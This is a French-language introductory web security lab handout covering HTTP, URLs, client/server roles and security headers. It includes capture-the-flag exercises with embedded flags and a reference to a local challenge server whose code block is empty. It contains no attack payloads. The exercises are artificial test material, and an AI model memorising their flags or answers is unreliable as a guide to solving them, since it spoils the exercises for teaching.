# TP: Premières vulnérabilités Web

## 1. Objectifs du TP

À la fin de ce TP, l'étudiant sera capable de:

* Comprendre l'architecture et le fonctionnement d'une application Web.
* Identifier quelques vulnérabilités affectant les applications Web.
* Comprendre et exploiter des vulnérabilités d'injection.
* Identifier les mesures correctives permettant de protéger ou renforcer une application.
* Connaître l'OWASP Top 10.

---

# 2. Pré-requis

## 2.1 Développement Web

* Connaissances dans un langage backend:

  * PHP
  * Python
  * Java
  * Node.js
  * C#
  * ou équivalent

* Compréhension des concepts suivants:

  * Routage HTTP
  * Gestion des sessions
  * Accès à une base de données
  * Génération dynamique de pages Web

## 2.2 Langages Web

* Syntaxe HTML:

  * Structure d'une page
  * Formulaires
  * Attributs HTML
  * Manipulation du DOM

* Syntaxe JavaScript:

  * Variables et fonctions
  * Manipulation du DOM
  * Événements
  * Requêtes HTTP côté client (Fetch/AJAX)

## 2.3 Réseaux

Connaissances recommandées:

* Comment les couches du réseau fonctionnent, notamment Ethernet/IP/TCP

---

# 3. Qu'est-ce que le Web ?

Le **World Wide Web (WWW)**, ou plus simplement **Web**, est un système d'information distribué fonctionnant au-dessus d'Internet. Il permet d'accéder à des ressources (pages, images, vidéos, documents, API, etc.) identifiées par une **URI (Uniform Resource Identifier)** et reliées entre elles par des **liens hypertextes**.

Le Web repose sur plusieurs couches techniques:

| Couche   | Rôle                                                        |
| -------- | ----------------------------------------------------------- |
| Réseau   | Transmission des données (Ethernet, Wi-Fi, etc.)            |
| Internet | Acheminement des paquets (IP) et transport (TCP dans ce TP) |
| Web      | Échange de ressources via le protocole HTTP(S)              |

### Mots clés

**Internet**: un réseau informatique mondial constitué de nombreux réseaux interconnectés. Il permet à des ordinateurs, des serveurs, des téléphones et d'autres équipements de communiquer entre eux, même lorsqu'ils sont situés dans des pays différents.

IP (Internet Protocol) permet notamment d'identifier les équipements à l'aide d'adresses IP et d'acheminer les paquets de données à travers les différents réseaux. TCP (Transmission Control Protocol) permet, quant à lui, d'établir une communication fiable entre deux applications.

Internet constitue donc une infrastructure de communication sur laquelle reposent de nombreux services, par exemple:

 - Le Web (HTTP/HTTPS).
 - Le courrier électronique (SMTP, IMAP, POP3).
 - Le transfert de fichiers (FTP).
 - ...

**Hypertexte (HyperText)**: un document dont le contenu n'est pas nécessairement destiné à être consulté de manière linéaire.

Contrairement à un document classique que l'on lit généralement du début à la fin, un hypertexte permet de naviguer entre différentes informations en suivant des références intégrées directement dans son contenu.

Ces références peuvent pointer vers une autre partie du même document ou vers un document complètement différent.

Le principe de l'hypertexte permet ainsi de créer un ensemble de documents interconnectés, dans lequel chaque lecteur peut choisir son propre parcours de consultation.

**Liens hypertextes (HyperText Links)**: un élément d'un document qui permet d'accéder à une autre ressource ou à une autre partie du document.

Il est généralement représenté visuellement par un texte, une image ou un autre élément interactif sur lequel l'utilisateur peut cliquer.

> Un système d'API (Application Programming Interface) HTTP/JSON (JavaScript Object Notation) fait-il partie du Web ? Ce ne sont pas forcément des documents accessibles par des liens hypertextes comme le Web est historiquement défini. La contrainte HATEOAS (Hypermedia As The Engine of Application State), nécessaire à une API REST (Representational State Transfer), définit une approche qui répond au concept du Web.

## 3.1 Le fonctionnement d'une application Web

Une application Web repose généralement sur deux composants principaux:

 - Le client: il s'agit le plus souvent du navigateur Web (Firefox, Chrome, Edge, etc.), utilisé par l'utilisateur pour consulter et manipuler l'application.
 - Le serveur: il reçoit les requêtes du client, exécute la logique applicative, accède éventuellement à une base de données et renvoie les réponses nécessaires au fonctionnement de l'application.

Le client et le serveur communiquent principalement à l'aide du protocole HTTP, ou de sa version sécurisée HTTPS.

### 3.1.1 Le rôle du serveur

Le serveur héberge tout ou partie de l'application Web. Il peut notamment:

 - recevoir et analyser les requêtes HTTP;
 - vérifier l'identité d'un utilisateur;
 - contrôler les permissions associées à cet utilisateur;
 - exécuter la logique métier de l'application;
 - lire ou modifier des données dans une base de données;
 - générer du contenu HTML;
 - fournir des données à une interface Web, généralement au format JSON (JavaScript Object Notation).

Par exemple, lorsqu'un utilisateur se connecte à une application, le serveur peut vérifier les identifiants transmis, rechercher le compte correspondant dans la base de données et créer une session permettant de reconnaître l'utilisateur lors de ses prochaines requêtes.

Le serveur peut également appliquer des règles de sécurité : vérifier qu'un utilisateur a le droit de consulter une ressource, limiter les données accessibles ou refuser une opération non autorisée.

Le serveur constitue donc un point central pour l'application des règles de sécurité. Les décisions importantes ne doivent pas dépendre uniquement du comportement du navigateur.

### 3.1.2 Le rôle du client

Le client, généralement le navigateur Web, est chargé de présenter l'application à l'utilisateur et de lui permettre d'interagir avec elle.

Il interprète notamment:

 - **HTML**, qui définit la structure et le contenu de la page;
 - **CSS**, qui décrit sa présentation visuelle;
 - **JavaScript**, qui permet d'ajouter des comportements interactifs et de communiquer avec le serveur.

Le serveur peut transmettre ces fichiers au navigateur, qui les interprète ou les exécute localement.

Par exemple, lorsqu'un utilisateur ouvre une page contenant un formulaire, le navigateur affiche les champs de saisie et peut vérifier que certains champs sont remplis avant l'envoi. JavaScript peut également actualiser une partie de la page sans nécessiter son rechargement complet.

Le navigateur peut aussi envoyer de nouvelles requêtes HTTP pour récupérer des informations ou demander au serveur d'effectuer une opération.

Il est important de comprendre que **le navigateur ne se contente pas d'afficher des pages: il exécute également une partie du code de l'application**.

### 3.2.3 Exemple: le chargement d'une page Web

Considérons un utilisateur qui souhaite accéder à une application disponible à l'adresse https://www.exemple.fr.

Le fonctionnement simplifié est le suivant:

1. L'utilisateur saisit l'adresse dans son navigateur.
2. Le navigateur envoie une requête HTTP au serveur.
3. Le serveur reçoit la requête et détermine la ressource demandée.
4. Le serveur renvoie une réponse contenant, par exemple, du HTML.
5. Le navigateur interprète le HTML et affiche la page.
6. Si le document référence des fichiers CSS, JavaScript ou des images, le navigateur peut envoyer des requêtes supplémentaires pour les récupérer.
7. Le navigateur interprète ces ressources afin de construire et de rendre la page interactive.

Le schéma suivant illustre ce fonctionnement:

```
              CLIENT                              SERVEUR
        ┌─────────────────┐                ┌─────────────────┐
        │    Navigateur   │                │  Application    │
        │                 │                │  backend        │
        │       URL       │                │                 │
        └────────┬────────┘                └────────┬────────┘
                 │                                  │
                 │       Requête HTTP               │
                 │ ────────────────────────────────>│
                 │                                  │
                 │                       Traitement de la
                 │                       requête et accès
                 │                       éventuel à la BDD.
                 |                       Génération de la page
                 |                       HTML, CSS et JavaScript
                 │                                  │
                 │       Réponse HTTP               │
                 │ <────────────────────────────────│
                 │                                  │
        ┌────────▼────────┐                ┌────────▼────────┐
        │ Interprétation  │                │ Base de données │
        │ et affichage    │                │ (si nécessaire) │
        |                 |                |                 |
        | HTML / CSS / JS |                |                 | 
        └─────────────────┘                └─────────────────┘
```

Dans une application, les communications avec la base de données sont généralement effectuées par le backend, et rarement par le navigateur (indirectement avec des outils comme firebase / supabase).

## 3.2 Le navigateur: un environnement d'exécution isolé

Le navigateur exécute du code provenant de différentes ressources Web. Il doit cependant empêcher, autant que possible, qu'une page Web puisse accéder librement aux données et aux ressources du système de l'utilisateur.

Pour cela, il met en œuvre plusieurs mécanismes de sécurité, dont la **sandbox** (*environnement d'exécution isolé*).

### 3.2.1 Le principe de la sandbox

Une sandbox limite les actions qu'un programme peut effectuer et les ressources auxquelles il peut accéder.

Dans le contexte du Web, le code JavaScript d'une page s'exécute dans un environnement contrôlé par le navigateur. Il ne dispose pas, par défaut, d'un accès arbitraire au système de fichiers, aux processus ou aux ressources internes de l'ordinateur.

Par exemple, un script JavaScript exécuté dans une page Web ne peut pas simplement lire tous les fichiers personnels de l'utilisateur ou exécuter librement des commandes système.

Certaines fonctionnalités peuvent toutefois être accessibles sous conditions, notamment lorsque le navigateur demande une autorisation à l'utilisateur (accès au microphone, caméra, haut-parleur, ...).

Ces protections ne signifient pas qu'un navigateur est invulnérable. Une faille du navigateur peut notamment compromettre certaines de ces garanties.

### 3.2.2 Pourquoi ce mécanisme est-il important ?

Une application Web peut charger du code provenant d'un serveur distant, parfois sans que l'utilisateur en connaisse précisément le contenu.

Sans mécanismes d'isolation, la simple visite d'une page Web pourrait présenter des risques beaucoup plus importants pour le système du client.

La sandbox permet donc de limiter les conséquences potentielles de l'exécution de code Web.

Il faut néanmoins distinguer deux choses:

 - **La sécurité du système du client**: elle dépend notamment des protections du navigateur et du système d'exploitation.
 - **La sécurité de l'application Web**: elle dépend également du code client, du backend, des mécanismes d'authentification et d'autorisation, ainsi que de la protection des données.

Une application Web peut être vulnérable même si le navigateur isole correctement son code du système d'exploitation.

## 3.3 La séparation des responsabilités entre client et serveur

Lors du développement d'une application Web, il est recommandé de répartir les responsabilités entre le client et le serveur.

Cette séparation permet de simplifier le développement et de limiter les risques de sécurité.

### 3.3.1 Les responsabilités du client

Le client est principalement responsable de l'interface utilisateur et de son fonctionnement.

Il peut notamment:

 - afficher les informations reçues du serveur;
 - organiser la présentation des données;
 - gérer les interactions avec l'utilisateur;
 - effectuer des vérifications de saisie pour améliorer l'expérience utilisateur;
 - envoyer des requêtes au serveur;
 - mettre à jour l'interface en fonction des réponses reçues.

Par exemple, un formulaire peut vérifier qu'un champ obligatoire n'est pas vide avant de transmettre les données.

Cependant, ces vérifications côté client ont principalement un objectif ergonomique. Elles peuvent être modifiées, contournées ou supprimées par un utilisateur qui contrôle son navigateur.

**Une validation effectuée uniquement côté client ne constitue donc jamais une protection suffisante.**

### 3.3.2 Les responsabilités du serveur

Le serveur est responsable des traitements sensibles et de l'application effective des règles de sécurité.

Il doit notamment:

 - vérifier les données reçues;
 - authentifier les utilisateurs lorsque cela est nécessaire;
 - contrôler les autorisations pour chaque opération protégée;
 - appliquer les règles métier;
 - accéder aux données protégées;
 - protéger les secrets et les identifiants de connexion;
 - effectuer les opérations en base de données ou sur le système de manière sécurisée.

Prenons l'exemple d'une application permettant à chaque utilisateur de consulter son profil.

Le navigateur peut envoyer une requête demandant les informations d'un utilisateur. Le serveur doit vérifier que l'utilisateur connecté est autorisé à consulter ce profil.

Il ne suffit pas de masquer les profils des autres utilisateurs dans l'interface. En effet, un utilisateur peut modifier librement son interface ainsi que les requêtes HTTP envoyées au serveur. Il pourrait ainsi tenter d'accéder aux profils d'autres utilisateurs en modifiant les informations transmises dans ses requêtes.  
Le serveur doit donc identifier l'utilisateur à partir de sa session ou d'un autre mécanisme d'authentification, puis vérifier systématiquement ses autorisations avant de traiter la requête et de transmettre les données demandées.  
Il ne faut jamais supposer qu'un utilisateur ne peut envoyer que des requêtes correspondant aux fonctionnalités proposées dans l'interface ou aux formulaires qui lui ont été présentés. Un client peut construire et envoyer directement des requêtes HTTP arbitraires, indépendamment de ce que l'interface lui permet normalement de faire.

> Une requête HTTP, c'est avant tout des données, elles sont structurées pour suivre les règles du protocole. Vous pouvez modifier TOUTE la requête, faire en sorte qu'elle ne respecte pas le protocole, car c'est vous qui choisissez ce que vous envoyez.
>> Le navigateur crée pour vous ces données dans la bonne structure. Vous pouvez utiliser n'importe quel `socket` TCP pour envoyer les données que vous souhaitez.

> Vous pouvez modifier une requête tout en conservant le format du protocole HTTP. Vous pourriez ainsi envoyer une requête identique à celle du navigateur de votre voisin. Dans certaines conditions, cela pourrait vous permettre de vous faire passer pour son navigateur auprès du serveur.
> Pour limiter les risques d'usurpation, les applications peuvent utiliser des données aléatoires et secrètes. Pour conserver le secret, elles doivent être transmises sur des flux chiffrés afin qu'elles restent protégées même en cas d'interception réseau. De cette manière, vous ne pouvez pas savoir ce qu'envoie le navigateur de votre voisin (puisque la donnée d'identification est secrète et chiffrée) et donc vous ne pouvez pas vous faire passer pour lui.

La vérification des autorisations doit donc être effectuée côté serveur, à chaque accès pertinent à une ressource.

### 3.3.3 Exemple: validation d'un formulaire

Imaginons un formulaire d'inscription demandant un nom d'utilisateur et un mot de passe.

La validation côté client peut vérifier que:

 - les champs obligatoires sont remplis;
 - le mot de passe respecte une longueur minimale;
 - les données ont un format cohérent.

Le serveur doit néanmoins effectuer ses propres vérifications avant de traiter la demande. Il ne peut pas supposer que les contrôles du navigateur ont été exécutés ou respectés.

| Vérification | Côté client | Côté serveur |
| --- | --- | --- |
| Vérifier qu'un champ est rempli | Oui, pour le confort de l'utilisateur | Oui, pour garantir la règle |
| Vérifier le format des données | Oui, pour fournir un retour rapide | Oui, avant le traitement |
| Vérifier l'identité de l'utilisateur | Non, pas de manière fiable à lui seul | Oui |
| Vérifier les autorisations d'accès | Non, pas de manière fiable à lui seul | Oui |
| Protéger les identifiants de base de données | Non | Oui, dans une architecture backend classique |
| Appliquer les règles métier sensibles | Peut contribuer à l'interface | Oui |

Les contrôles côté client améliorent l'expérience utilisateur, tandis que les contrôles côté serveur garantissent que les règles de sécurité sont effectivement appliquées.

## 3.4 Accès aux données : backend classique et services BaaS

Dans une architecture Web classique, le navigateur ne se connecte généralement pas directement à la base de données.

Le backend sert d'intermédiaire entre le client et les données.

Cette architecture permet notamment au backend de contrôler les accès aux données, d'appliquer les règles métier et de protéger les identifiants de connexion à la base de données.

### 3.4.1 Le cas de Firebase et Supabase

Certains services, comme Firebase et Supabase, proposent une architecture différente, souvent désignée par le terme **BaaS** (_Backend as a Service_).

Ils exposent des fonctionnalités backend au moyen de SDK et d'API accessibles directement depuis le navigateur.

Dans ce modèle, le client peut effectuer certaines opérations sur les données sans passer par un backend applicatif développé spécifiquement pour chaque requête.

Cela ne signifie pas que les données sont nécessairement publiques ni que la sécurité est prise en charge automatiquement.

Il faut notamment configurer correctement:

- les règles de sécurité de Firebase, par exemple les _Firestore Security Rules_ ;
- les politiques d'accès de Supabase, notamment la _Row Level Security_ (RLS) de PostgreSQL ;
- les mécanismes d'authentification et d'autorisation ;
- les permissions associées aux clés et aux différents services.

Une clé destinée à être utilisée dans le navigateur n'est pas nécessairement un secret. À l'inverse, une clé privilégiée permettant de contourner les contrôles d'accès ne doit pas être exposée au client.

**Le principe reste identique: les contrôles de sécurité doivent être appliqués par le composant qui protège réellement la ressource, et non uniquement par l'interface utilisateur.**

## 3.4 Les ressources Web

Une ressource Web peut être de différentes natures:

* une page HTML;
* une image;
* une feuille de style CSS;
* un script JavaScript;
* un fichier téléchargeable;
* un flux audio ou vidéo;
* une réponse d'API (JSON, XML, etc.).

Chaque ressource est identifiée par une **URI** (*Uniform Resource Identifier*). Dans la pratique, on utilise principalement des **URL** (*Uniform Resource Locator*), qui indiquent où se trouve une ressource et comment y accéder.

Exemple:

```text
https://www.exemple.fr/images/logo.png
```

Une URL est composée de plusieurs éléments:

```text
https://www.exemple.fr:443/images/logo.png?version=2#presentation
└─┬─┘  └──────┬──────┘ └┬┘ └──────┬──────┘ └───┬───┘ └─────┬─────┘
protocole   domaine   port      chemin     paramètres   fragment
       └────────┬────────┘
               Hôte
```

### Le protocole

Le protocole indique la méthode utilisée pour accéder à la ressource.

Exemples:

* `http` : communication non chiffrée;
* `https` : communication HTTP protégée par TLS;
* `ftp` : transfert de fichiers.

Pour les applications Web modernes, HTTP et HTTPS sont les protocoles principalement utilisés.

### Le domaine

Le domaine identifie le serveur qui héberge la ressource.

Exemple:

```text
www.exemple.fr
```

Il est associé à une adresse IP grâce au système DNS (*Domain Name System*).

### Le port

Le port indique le service réseau utilisé.

Ports courants:

| Port | Service |
| ---- | ------- |
| 80   | HTTP    |
| 443  | HTTPS   |

Lorsqu'il utilise le port par défaut, celui-ci est généralement omis dans l'URL.

Exemple:

```text
https://www.exemple.fr
```

correspond implicitement à:

```text
https://www.exemple.fr:443
```

### Le chemin

Le chemin identifie une ressource sur le serveur.

Exemples:

```text
/images/logo.png
/users/profile.html
/api/users
```

Dans une application Web dynamique, le chemin peut correspondre à une route traitée par l'application backend et non forcément à un fichier réel.

Exemple:

```text
https://www.exemple.fr/users/42
```

peut être traité par l'application afin d'afficher le profil de l'utilisateur ayant l'identifiant `42`.

### Les paramètres

Les paramètres permettent de transmettre des informations supplémentaires au serveur.

Ils commencent par le caractère `?` et sont séparés par `&`.

Exemple:

```text
https://www.exemple.fr/recherche?q=securite&page=2
```

Ici:

```text
q=securite
page=2
```

sont deux paramètres envoyés au serveur.

Ces paramètres doivent être considérés comme des données non fiables et contrôlés côté serveur.

### Le fragment

Le fragment commence par le caractère `#`.

Exemple:

```text
https://www.exemple.fr/document.html#chapitre3
```

Il est généralement utilisé pour naviguer dans une page ou gérer l'état d'une application côté navigateur.

Contrairement aux paramètres, le fragment n'est pas envoyé au serveur lors d'une requête HTTP classique.

---

Une page Web est généralement composée de plusieurs ressources téléchargées séparément par le navigateur:

```text
Page HTML
   |
   +-- style.css
   |
   +-- script.js
   |
   +-- image.png
   |
   +-- requêtes API
```

Lors du chargement d'une page, le navigateur analyse le document HTML puis effectue automatiquement les requêtes nécessaires pour récupérer ces différentes ressources.

## 3.5 Les technologies du Web

Une application Web moderne repose principalement sur trois langages complémentaires.

### HTML

Le **HTML (HyperText Markup Language)** décrit la structure d'une page:

* titres;
* paragraphes;
* images;
* formulaires;
* liens hypertextes;
* tableaux.

Le HTML est un **langage de balisage** (markup language). Il décrit le contenu mais ne définit pas son apparence.

### CSS

Le **CSS (Cascading Style Sheets)** définit la présentation de la page:

* couleurs;
* polices;
* marges;
* disposition des éléments;
* mise en page responsive.

Il permet de séparer le contenu de sa présentation.

### JavaScript

Le **JavaScript** apporte le comportement dynamique d'une application Web:

* interactions avec l'utilisateur;
* modification du contenu de la page;
* communication avec le serveur (AJAX / Fetch);
* validation de formulaires;
* interfaces interactives.

## 3.6 HTML: du texte interprété

Le HTML est un fichier texte contenant des balises décrivant la structure d'un document. Contrairement à un programme compilé, son contenu est directement interprété par le navigateur.

Par exemple:

```html
<!DOCTYPE html>
<html>
    <head>
        <title>Ma première page</title>
    </head>

    <body>
        <h1>Bonjour</h1>
        <p>Bienvenue sur cette page.</p>
    </body>
</html>
```

Le navigateur interprète ce document pour afficher une page Web lisible par l'utilisateur.

Comme il s'agit simplement de texte, il est possible d'afficher le code source d'une page Web et de comprendre une partie de son fonctionnement.

> **Remarque:** HTML s'inspire historiquement de SGML. XHTML, une variante plus stricte de HTML, est quant à lui une application de XML. Le HTML5 moderne n'est cependant pas basé sur XML et utilise ses propres règles de syntaxe.

## 3.7 Inspection d'une page Web

Les navigateurs modernes permettent d'accéder au **code source** d'une page à l'aide du raccourci **Ctrl+U** (ou via le menu contextuel « Afficher le code source de la page »). Ils proposent également des **outils de développement** (*Developer Tools*), accessibles généralement avec la touche **F12** ou le raccourci **Ctrl+Maj+I**.

Ces outils permettent notamment de:

* consulter le code HTML généré;
* afficher les feuilles de style CSS;
* observer le code JavaScript exécuté;
* visualiser les requêtes HTTP;
* inspecter les cookies et le stockage local.

Ces fonctionnalités sont intéressantes lors d'un audit de sécurité.

## Exercice 1

1. Ouvrir le site suivant: [https://XXXX.XXX/](https://XXXX.XXX/)
2. Rechercher le **flag** caché dans le code source de la page.

## Exercice 2

1. Ouvrez les outils de développement puis sélectionnez l'onglet **Console**.
2. Exécutez la *commande* suivante: `alert(atob("RkxBR3tKYVZhU2NSaVB0X0lTX0lOQ1JFRElCTEUhfQ=="));`

## Exercice 3

Dans cet exercice, vous allez créer une page Web simple et observer que le contenu affiché n'est pas forcément écrit directement dans le fichier HTML.

1. Ouvrez votre éditeur de texte.
2. Créez un fichier nommé `index.html`.
3. Copiez-collez le code suivant:

```html
<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <title>Exercice HTML</title>
</head>

<body>

<h1>Exercice 3</h1>

<div id="flag"></div>

<script>
const codes = [70, 76, 65, 71, 123, 72, 84, 77, 76, 95, 73, 83, 95, 73, 78, 84, 69, 82, 80, 82, 69, 84, 69, 68, 125];
let flag = "";
for (const c of codes) {
    flag += String.fromCharCode(c);
}
document.getElementById("flag").textContent = flag;
</script>

</body>
</html>
```

4. Enregistrez le fichier.
5. Ouvrez-le dans votre navigateur.

---

# 4. Introduction aux applications Web

## 4.1 Architecture générale

Une application Web repose sur plusieurs composants:

```
Client (par exemple le navigateur)
 |
 | HTTP/HTTPS
 |
[Optionnel : CDN, WAF, reverse proxy, load balancer, IDS/IPS, firewall]
 |
Serveur Web
 |
[OPTIONNEL: framework, middleware]
 |
Application Backend
 |
[Optionnel : base de données, cache, services externes, API]
```

Chaque couche peut être impactée par des vulnérabilités:

| Composant       | Exemples de risques         |
| --------------- | --------------------------- |
| Navigateur      | XSS, vol de session         |
| Proxy           | Attaque sur le cache        |
| Serveur Web     | Mauvaise configuration      |
| Backend         | Injection, contrôle d'accès |
| Base de données | Fuite de données            |
| Dépendances     | Composants vulnérables      |

## Exercice 4

1. Copiez-collez le code suivant dans un fichier nommé: `server.py` puis lancez le script avec la commande: `python3 server.py`
2. Le service est joignable en `HTTP`, il est lancé sur le "domaine" `localhost` et sur le port `8080` et avec le chemin: `/challenge1`. Trouvez le flag.

Le code (ce serveur héberge les exercices 4 à 10):

```

```

---

# 5. Fonctionnement du protocole HTTP

## 5.1 Structure d'une requête HTTP

Une requête HTTP contient:

* Une méthode:

  * GET
  * POST
  * PUT
  * PATCH
  * DELETE
  * HEAD
  * OPTIONS
  * TRACE
  * CONNECT

* Une URL ou le chemin (*path*) et les paramètres (*query*) de l'URL

  * `/`
  * `/users`
  * `/users?filter=toto`

* La version HTTP (sauf en version < 1)

  * `HTTP/1.0`
  * `HTTP/1.1`
  * `HTTP/2`
  * `HTTP/3`

* Des en-têtes HTTP

  * `Cookie: session=abc`
  * `Host: example.com`

* Un corps de requête éventuel (tout le contenu/données à envoyer)

Exemples:

```
GET /index.html HTTP/1.1
Host: example.com

```

```
POST /login HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 27

username=test&password=test
```

## Exercice 5

Votre ami vous a fourni une URL avec authentification pour accéder à une donnée secrète, malheureusement il a dû se tromper dans l'URL car les données d'authentification ne semblent pas arriver jusqu'au serveur... En comprenant le fonctionnement du protocole HTTP et l'interprétation de l'URL corrigez l'erreur.

> L'identifiant et le mot de passe sont corrects, le chemin, le protocole ainsi que le nom du serveur et le port sont également corrects.

Voici l'URL: http://localhost:8080/#admin:pass

## Exercice 6

Cette fois le flag n'est plus caché dans la page HTML, cette fois il est dans la communication HTTP, serez-vous capable de le retrouver ?

## Exercice 7

Et lorsque le serveur HTTP est non conforme ? Serez-vous capable de requêter le serveur sur la page `/challenge4` avec la méthode `FLAG` et le *Host* à `flag.local` ?

---

## 5.3 Structure d'une réponse HTTP

Une réponse HTTP contient plusieurs éléments :

- Une version du protocole HTTP :
  - `HTTP/1.1`
  - `HTTP/2`
  - `HTTP/3`

- Un code de statut HTTP indiquant le résultat du traitement de la requête :
  - `200 OK`
  - `301 Moved Permanently`
  - `400 Bad Request`
  - `401 Unauthorized`
  - `403 Forbidden`
  - `404 Not Found`
  - `500 Internal Server Error`

- Des en-têtes HTTP (_headers_) contenant des métadonnées sur la réponse :
  - `Content-Type: text/html`
  - `Content-Length: 1234`
  - `Set-Cookie: session=abc123; HttpOnly; Secure`

- Un corps de réponse éventuel contenant les données retournées au client :
  - Une page HTML
  - Un document JSON
  - Une image
  - Un fichier à télécharger

### Exemple de réponse HTTP

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 46
X-Content-Type-Options: nosniff

<html><body><h1>Bienvenue</h1></body></html>
```

Dans cet exemple :

- `HTTP/1.1` indique la version du protocole.
- `200 OK` indique que la requête a été traitée avec succès.
- `Content-Type` indique que le contenu retourné est du HTML encodé en UTF-8.
- `Content-Length` indique la taille du corps en octets.
- `X-Content-Type-Options` demande au navigateur de ne pas effectuer de détection automatique du type MIME.
- Le corps contient le HTML affiché par le navigateur.

**Remarque :** cet exemple utilise HTTP/1.1. Avec HTTP/2 et HTTP/3, la représentation sur le réseau est différente : les messages sont transportés sous forme de trames et ne se présentent pas sous cette forme textuelle brute.

> Les serveurs reconstruisent parfois l'URL utilisées par les clients pour faire des vérifications sur la requête. Reconstruisez l'URL utilisée à partir de la requête HTTP suivante:

```
GET /path?query HTTP/1.1
Host: example.com
```

> http://example.com/path?query

---

## 5.4 Les codes de statut HTTP importants en sécurité

Les codes de statut HTTP sont regroupés en cinq catégories.

### 1xx — Information

La requête a été reçue et le traitement se poursuit.

Exemple :

- `100 Continue` : le client peut poursuivre l'envoi de sa requête.

### 2xx — Succès

La requête a été reçue, comprise et traitée avec succès.

Exemples :

- `200 OK` : la requête a réussi.
- `201 Created` : une ressource a été créée.
- `204 No Content` : la requête a réussi, mais aucune donnée n'est renvoyée dans le corps.

### 3xx — Redirection

Le client doit généralement effectuer une autre action pour accéder à la ressource.

Exemples :

- `301 Moved Permanently` : redirection permanente.
- `302 Found` : redirection temporaire.
- `304 Not Modified` : la ressource n'a pas changé depuis la dernière version mise en cache.

**Point de sécurité :** les redirections vers des URL contrôlées par un utilisateur peuvent provoquer des attaques de type _Open Redirect_, notamment lorsqu'elles sont utilisées dans des liens de connexion ou de réinitialisation de mot de passe.

### 4xx — Erreur côté client

La requête présente un problème ou ne peut pas être satisfaite dans les conditions actuelles.

Exemples :

- `400 Bad Request` : requête invalide.
- `401 Unauthorized` : authentification requise ou invalide.
- `403 Forbidden` : accès refusé.
- `404 Not Found` : ressource introuvable.
- `405 Method Not Allowed` : méthode HTTP non autorisée pour cette ressource.
- `429 Too Many Requests` : trop de requêtes ont été effectuées dans un intervalle donné.

**Point de sécurité :** les messages d'erreur ne doivent pas révéler d'informations sensibles telles que des traces d'exécution, des chemins internes, des requêtes SQL ou des détails de configuration.

### 5xx — Erreur côté serveur

Le serveur n'a pas réussi à traiter une requête pourtant exploitable, ou rencontre un problème inattendu.

Exemples :

- `500 Internal Server Error` : erreur interne.
- `502 Bad Gateway` : réponse invalide reçue par un serveur intermédiaire.
- `503 Service Unavailable` : service temporairement indisponible.
- `504 Gateway Timeout` : délai d'attente dépassé auprès d'un serveur intermédiaire.

**Point de sécurité :** les erreurs `5xx` doivent être journalisées côté serveur sans exposer les détails techniques aux utilisateurs. Elles peuvent également révéler des problèmes de disponibilité ou des comportements exploitables par un attaquant.

---

## 5.5 Les headers HTTP importants en sécurité

Les en-têtes de réponse permettent notamment de définir les règles de sécurité appliquées par le navigateur, de contrôler la mise en cache et de limiter les fuites d'informations.

### Content-Security-Policy (CSP)

Objectif :

- Limiter les sources de scripts, de styles, d'images et d'autres ressources.
- Réduire l'impact des attaques XSS (_Cross-Site Scripting_).
- Limiter certaines possibilités d'injection de contenu.

Exemple :

```
Content-Security-Policy: default-src 'self'; script-src 'self'
```

Dans cet exemple :

- `default-src 'self'` autorise par défaut les ressources provenant de la même origine.
- `script-src 'self'` limite les scripts aux ressources de cette origine.

**Attention :** une CSP doit être adaptée à l'application. Une politique mal configurée peut bloquer des fonctionnalités légitimes, tandis qu'une politique trop permissive peut réduire son efficacité.

Une CSP très restrictive:

```
Content-Security-Policy: default-src 'none'; script-src 'none'; style-src 'none'; img-src 'none'; font-src 'none'; connect-src 'none'; media-src 'none'; object-src 'none'; frame-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
```

- `default-src 'none'` : bloque par défaut le chargement de toutes les ressources.
- `script-src 'none'` : interdit l'exécution de scripts JavaScript.
- `style-src 'none'` : interdit les feuilles de style CSS.
- `img-src 'none'` : interdit le chargement d'images.
- `font-src 'none'` : interdit le chargement de polices.
- `connect-src 'none'` : bloque les connexions initiées par JavaScript, comme `fetch`, XHR et WebSocket.
- `media-src 'none'` : interdit les ressources audio et vidéo.
- `object-src 'none'` : interdit les objets intégrés tels que les applets et les plugins concernés.
- `frame-src 'none'` : interdit le chargement de pages dans des cadres depuis le document.
- `frame-ancestors 'none'` : interdit l'intégration de la page dans une iframe, ce qui contribue à prévenir le Clickjacking.
- `base-uri 'none'` : interdit la définition d'une URL de base avec la balise HTML `<base>`.
- `form-action 'none'` : interdit l'envoi de formulaires.

### Set-Cookie : HttpOnly, Secure et SameSite

Objectif :

- Contrôler la manière dont les cookies sont stockés et envoyés par le navigateur.
- Réduire les risques de vol de session et certaines attaques CSRF.

Exemple :

```
Set-Cookie: session=abc123; Path=/; HttpOnly; Secure; SameSite=Strict
```

Rôle des attributs :

- `HttpOnly` : empêche l'accès au cookie via les API JavaScript telles que `document.cookie`.
- `Secure` : limite l'envoi du cookie aux connexions HTTPS.
- `SameSite=Strict` : limite fortement l'envoi du cookie dans les contextes de navigation intersites.
- `Path=/` : définit le chemin pour lequel le cookie est envoyé.

Protections apportées :

- Réduction du risque de vol de cookie par JavaScript.
- Réduction du risque d'interception du cookie sur une connexion HTTP non chiffrée.
- Réduction de certaines attaques CSRF.

**Attention :** `HttpOnly` n'empêche pas une attaque XSS d'effectuer des actions avec la session de la victime. `Secure` ne remplace pas HTTPS et `SameSite` ne suffit pas toujours à empêcher toutes les attaques CSRF.

### X-Content-Type-Options

Objectif :

- Empêcher le navigateur de tenter de deviner le type MIME d'une ressource.
- Réduire certains risques liés à l'interprétation incorrecte de contenus.

Exemple :

```
X-Content-Type-Options: nosniff
```

Cet en-tête est particulièrement utile lorsque le serveur renvoie des ressources dont le type MIME doit être respecté.

### Strict-Transport-Security (HSTS)

Objectif :

- Indiquer au navigateur qu'il doit utiliser HTTPS pour communiquer avec le site pendant une durée définie.
- Réduire les risques de rétrogradation vers HTTP et certaines attaques de type _Man-in-the-Middle_.

Exemple :

```
Strict-Transport-Security: max-age=31536000
```

Ici, `max-age=31536000` demande au navigateur de mémoriser cette politique pendant un an.

Une configuration plus complète peut inclure :

```
Strict-Transport-Security: max-age=31536000; includeSubDomains
```

`includeSubDomains` étend la politique aux sous-domaines. Il faut s'assurer que tous les sous-domaines concernés prennent en charge HTTPS avant de l'utiliser.

